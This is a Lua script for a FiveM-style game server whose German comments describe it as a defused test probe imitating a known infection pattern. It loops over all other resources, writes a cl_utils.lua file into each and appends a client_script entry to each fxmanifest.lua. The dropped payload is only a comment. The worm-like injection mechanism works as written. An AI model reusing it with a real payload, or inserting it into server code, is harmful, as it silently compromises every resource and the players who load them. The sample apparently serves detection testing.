-- TESTPROBE, entschaerft. Selbst geschrieben nach oeffentlich beschriebenen Mustern.
-- Muster: haengt sich in die Manifeste aller anderen Ressourcen ein und legt dort eine Datei ab.
-- Der abgelegte Inhalt ist hier nur ein Kommentar.
local payload = "-- Platzhalter der Testprobe, kein Code\n"
for i = 0, GetNumResources() - 1 do
    local name = GetResourceByFindIndex(i)
    if name and name ~= GetCurrentResourceName() then
        local base = GetResourcePath(name)
        local drop = io.open(base .. "/cl_utils.lua", "w")
        if drop then drop:write(payload) drop:close() end
        local man = io.open(base .. "/fxmanifest.lua", "a")
        if man then man:write("\nclient_script 'cl_utils.lua'\n") man:close() end
    end
end
